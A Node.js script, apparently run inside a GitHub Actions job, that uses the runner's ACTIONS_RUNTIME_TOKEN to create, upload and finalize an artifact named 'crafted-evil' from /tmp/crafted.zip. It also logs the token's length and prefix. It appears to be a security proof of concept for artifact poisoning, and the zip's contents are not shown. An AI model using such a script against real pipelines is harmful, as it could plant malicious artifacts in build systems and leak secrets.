const fs = require("fs");
const crypto = require("crypto");

async function main() {
  const base = process.env.ACTIONS_RESULTS_URL.replace(/\/+$/, "") +
    "/twirp/github.actions.results.api.v1.ArtifactService/";
  const tok = process.env.ACTIONS_RUNTIME_TOKEN;
  console.log("RESULTS_URL set:", !!process.env.ACTIONS_RESULTS_URL);
  console.log("TOKEN len:", (tok || "").length, "prefix:", (tok || "").slice(0, 4));
  const name = "crafted-evil";
  const zdata = fs.readFileSync("/tmp/crafted.zip");

  async function post(ep, body) {
    const r = await fetch(base + ep, {
      method: "POST",
      headers: { "Authorization": "Bearer " + tok, "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
    const t = await r.text();
    console.log(ep, r.status, t.slice(0, 300));
    if (!r.ok) throw new Error(ep + " -> " + r.status);
    return JSON.parse(t);
  }

  const c = await post("CreateArtifact", { name, version: 4 });
  const url = c.signedUploadUrl;

  const put = await fetch(url, {
    method: "PUT",
    headers: { "x-ms-blob-type": "BlockBlob", "Content-Length": String(zdata.length) },
    body: zdata,
  });
  console.log("PUT blob", put.status, (await put.text()).slice(0, 200));
  if (!put.ok && put.status !== 201) throw new Error("PUT -> " + put.status);

  const h = crypto.createHash("sha256").update(zdata).digest("hex");
  await post("FinalizeArtifact", { name, size: String(zdata.length), hash: "sha256:" + h });
  console.log("DONE");
}

main().catch(e => { console.error(e); process.exit(1); });
